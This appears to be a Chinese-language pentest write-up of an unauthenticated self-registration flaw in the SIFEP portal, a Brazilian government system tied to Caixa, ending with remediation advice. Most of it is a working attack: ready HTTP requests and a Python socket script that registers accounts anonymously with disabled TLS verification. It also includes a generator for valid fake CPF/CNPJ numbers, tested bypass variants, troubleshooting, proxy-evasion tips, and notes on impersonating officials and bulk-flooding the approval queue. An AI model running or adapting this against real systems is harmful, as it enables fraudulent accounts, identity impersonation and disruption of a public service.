# SIFEP 门户 /sifep-portal/ws/loginPortal/cadastrar 匿名自注册

## 结论

SIFEP 门户（Java/Spring + Hibernate，Angular 前端）的**建号端点**落在鉴权白名单之外。
零账号、零会话、零 Cookie，**只需**两个头：

```
authCode: 4                     # 前端 main.js 里硬编码的默认值
Content-Type: application/json
```

即可向真实持久化层写入新账号。服务端不校验：
- 邮箱归属（任意 `@caixa.gov.br` 域名地址直接接受）
- 邮箱验证码 / 图形验证码（**完全没有**）
- 请求频率（无限速，可批量）
- CPF / CNPJ 真实性（只校验格式与唯一性）
- `tipoUsuarioId` / `orgaoId` / `municipioId` / `unidadeCaixa` 的合法性

**利用上限（必须写进报告）**：新账号初始 `icAtivo = 0`，需内部 GIGOV 的 `validador`
人工审批后才可用，故本条**不构成即时会话接管**。实际风险是账号预置 /
冒名身份排队审批 / 审批队列与数据噪声（可批量灌号）。

## 前置条件

- 目标 SIFEP 门户 443 可达；环境子域形如 `<env>.cedesrj.mobilidade.<org>`（des/hml/prd）。
- 零账号、零会话、零 Cookie、零 Authorization。
- 一个校验位正确的 CPF（11 位）与 CNPJ（14 位），见文末生成脚本。
- **必须原生 socket + TLS 直连**（实测 TLS1.2 / AES256-GCM-SHA384）或
  `curl --resolve <host>:443:<origin_ip>`；走 mitmproxy/httpx/系统代理会拿到 403/502 或假 200，
  这是该类目标的第一误报来源。

## 1) 匿名建号（核心请求）

```http
POST /sifep-portal/ws/loginPortal/cadastrar HTTP/1.1
Host: <SIFEP_HOST>
authCode: 4
Content-Type: application/json
Content-Length: <n>
Connection: close

{"email":"self.reg.0001@example.invalid",
 "nomecompleto":"PENTEST ARTEX",
 "senha":"<SENHA_ESCOLHIDA>",
 "confirmasenha":"<SENHA_ESCOLHIDA>",
 "cpf":"<11位有效CPF>",
 "tipoUsuarioId":3,
 "cnpj":"<14位有效CNPJ>",
 "telefoneFixo":"6133334444","dddFixo":"61",
 "telefoneCelular":"61999998888","dddCelular":"61",
 "ufId":7,"municipioId":882,"orgaoId":1,
 "abrangenciaIdFake":"SM","abrangenciaId":1,
 "unidadeCaixa":null,"icAtivo":1,"cargo":"PENTEST"}
```

```http
HTTP/1.1 200
{"temErro":false,"msgsErro":["Leitura feita com sucesso."]}
```

**反证（区分真实建号与静态桩）**：空 body，或只给 `{"email":...}`，返回

```json
{"temErro":true,"msgsErro":["Erro ao Cadastrar Usuario"]}
```

说明 200 成功不是"什么都答成功"的桩，而是真的进入了建号持久化流程。

注：请求体里的 `"icAtivo":1` 会被服务端忽略/覆盖，实测建号后落库恒为 0。

## 2) 证明账号与口令真的入库（关键判据）

```http
POST /sifep-portal/ws/loginPortal/login HTTP/1.1
Host: <SIFEP_HOST>
authCode: 4
Content-Type: application/json

{"email":"self.reg.0001@example.invalid","senha":"<SENHA_ESCOLHIDA>"}
```

```http
HTTP/1.1 200
{"temErro":false,
 "msgsErro":["Usuário inativo. Favor entrar em contato com a GIGOV de vinculação do seu município."],
 "usuario":{"icAtivo":0,"permissoes":[],...}}
```

无 `Set-Cookie`、无 token —— 未建立会话。

**必须做的三态差分**：同账号换错误口令

```http
POST /sifep-portal/ws/loginPortal/login   {"email":"<同一邮箱>","senha":"Wrong@999"}
```

```http
HTTP/1.1 200
{"temErro":true,"msgsErro":["Usuario ou senha inválidos"]}
```

正确口令进入状态判断分支（`icAtivo=0`）、错误口令直接被拒 →
排除"任意口令都回 inativo"的伪象，坐实凭据真实存储。

## 3) 第三方独立确认持久化（可选，破坏性）

`esqueciSenha` 对已注册邮箱与未注册邮箱应答不同：

```
POST /sifep-portal/ws/loginPortal/esqueciSenha   {"email":"<刚注册邮箱>"}
→ 200 {"temErro":false,...}

POST /sifep-portal/ws/loginPortal/esqueciSenha   {"email":"zz_nonexistent_9q8w@example.invalid"}
→ 200 {"temErro":true,"msgsErro":["Email não cadastrado ou inválido."]}
```

**注意**：`esqueciSenha` 会重置该账号口令（破坏性），验证完不要再用旧口令登录；
若本轮还想复用凭据，跳过此步。

## 4) 绕过面与边界（实测过、可省时间）

| 变体 | 结果 |
|---|---|
| `tipoUsuarioId` = 2/3/4/5/6/7/8/9/10/11 | 全部建号成功 |
| 邮箱域名换成 `@caixa.gov.br` | 成功，无域名归属校验 |
| `unidadeCaixa` = 5344 / 7124 | 成功，不校验单位是否存在 |
| `icAtivo` 传 1 | 落库仍为 0 |
| 建号后登录 | 恒 `icAtivo=0`，需 GIGOV validador 人工审批 |

**不要为了"拿到会话"反复试**：`icAtivo=0` 是设计上的审批门槛，不是可绕过的校验逻辑
（未发现任何自审批 / 状态篡改端点）。

## 复现脚本（原生 socket + TLS）

```python
import json, random, socket, ssl

HOST = "<SIFEP_HOST>"        # 例：des.cedexxx.mobilidade.<org>
IP   = "<ORIGIN_IP>"         # 直连源站，避开代理
PORT = 443

def cpf():
    d = [random.randint(0, 9) for _ in range(9)]
    for n in (9, 10):
        s = sum(d[i] * (n + 1 - i) for i in range(n))
        r = (s * 10) % 11
        d.append(0 if r == 10 else r)
    return "".join(map(str, d))

def cnpj():
    d = [random.randint(0, 9) for _ in range(8)] + [0, 0, 0, 1]
    w1 = [5, 4, 3, 2, 9, 8, 7, 6, 5, 4, 3, 2]
    r = sum(a * b for a, b in zip(d, w1)) % 11
    d.append(0 if r < 2 else 11 - r)
    w2 = [6] + w1
    r = sum(a * b for a, b in zip(d, w2)) % 11
    d.append(0 if r < 2 else 11 - r)
    return "".join(map(str, d))

def req(method, path, body=None):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with socket.create_connection((IP, PORT), timeout=20) as s:
        with ctx.wrap_socket(s, server_hostname=HOST) as ts:
            b = json.dumps(body).encode() if body is not None else b""
            head = (f"{method} {path} HTTP/1.1\r\nHost: {HOST}\r\n"
                    f"authCode: 4\r\nContent-Type: application/json\r\n"
                    f"Content-Length: {len(b)}\r\nConnection: close\r\n\r\n").encode()
            ts.sendall(head + b)
            buf = b""
            while True:
                c = ts.recv(65535)
                if not c:
                    break
                buf += c
            return buf.decode("utf-8", "replace")

email = "self.reg.0001@example.invalid"
pwd   = "SenhaForte@2026"

print(req("POST", "/sifep-portal/ws/loginPortal/cadastrar", {
    "email": email, "nomecompleto": "PENTEST ARTEX",
    "senha": pwd, "confirmasenha": pwd,
    "cpf": cpf(), "tipoUsuarioId": 3, "cnpj": cnpj(),
    "telefoneFixo": "6133334444", "dddFixo": "61",
    "telefoneCelular": "61999998888", "dddCelular": "61",
    "ufId": 7, "municipioId": 882, "orgaoId": 1,
    "abrangenciaIdFake": "SM", "abrangenciaId": 1,
    "unidadeCaixa": None, "icAtivo": 1, "cargo": "PENTEST"}))

print(req("POST", "/sifep-portal/ws/loginPortal/login",
          {"email": email, "senha": pwd}))          # 期望 icAtivo=0
print(req("POST", "/sifep-portal/ws/loginPortal/login",
          {"email": email, "senha": "Wrong@999"}))  # 期望 "Usuario ou senha inválidos"
```

## 判据汇总

| 动作 | 成立判据 |
|---|---|
| 匿名建号 | 200 且 `temErro:false` + `"Leitura feita com sucesso."` |
| 非静态桩 | 空体/仅 email → `temErro:true`「Erro ao Cadastrar Usuario」 |
| 凭据入库 | 正确口令 → `Usuário inativo`（`icAtivo=0`）；错误口令 → `Usuario ou senha inválidos` |
| 独立持久化确认 | `esqueciSenha` 本账号 `temErro:false` vs 未注册邮箱 `Email não cadastrado ou inválido.` |
| 无会话 | 登录响应无 `Set-Cookie`、无 token、`permissoes:[]` |

## 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 502 / HTML 错误页 | 走了 mitmproxy/httpx/系统代理 | 原生 socket，或 `curl --noproxy '*' --resolve` 钉源站 |
| 401 `Não autorizado o código de acesso N` | 路径打错（如 `/ws/auth/`）或环境不对 | 核对 `/sifep-portal` 前缀；换 env 子域 |
| 200 但 `Erro ao Cadastrar Usuario` | 缺字段 / CPF 校验位错 / CPF-CNPJ 已被占用 | 补全 DTO；换有效且未注册的税号 |
| 200 但 body 是 SPA 首页 HTML | 少了 `/sifep-portal` context path 或被前置回落 | 核对路径前缀 |
| 建号成功但登录回「Email não cadastrado」 | 注册与登录打到了不同环境/实例 | 全流程固定同一 Host 与同一源 IP |
| 登录一直 `icAtivo=0` | **正常现象**，不是失败 | 需内部 GIGOV validador 人工审批 |

## 影响面

- 匿名批量创建"待审批"账号：可冒用任意 CPF/CNPJ、伪造 `@caixa.gov.br` 身份、
  伪造所属机构/单位，进入人工审批队列 → 审批侧社会工程、队列与数据噪声（可作 DoS）。
- 无即时权限：`icAtivo=0` + `permissoes:[]`，不下发会话。
- 与同平台条目互补：本条是 `loginPortal` 的**写/建号**面（`/ws/generic/*` 的未授权写见
  `sifep-portal-ws-generic-unauth-write-faleconosco-doc-cnpj-en`；
  login 的 Jackson 异常回显见 `sifep-门户-sifep-portal-ws-loginportal-login-jackson-未捕获异常原文回`）。

## 修复建议

- `/ws/loginPortal/cadastrar` 纳入鉴权/网关校验，不要以 `authCode` 这种前端常量当边界；
- 强制邮箱验证（一次性 token）+ 图形/行为验证码 + 按 IP/邮箱/税号的速率限制；
- 服务端回填并锁定 `icAtivo=0`、忽略客户端提交的状态与权限字段；
- CPF/CNPJ 做真实性校验（Receita 校验或至少强唯一性 + 黑名单）。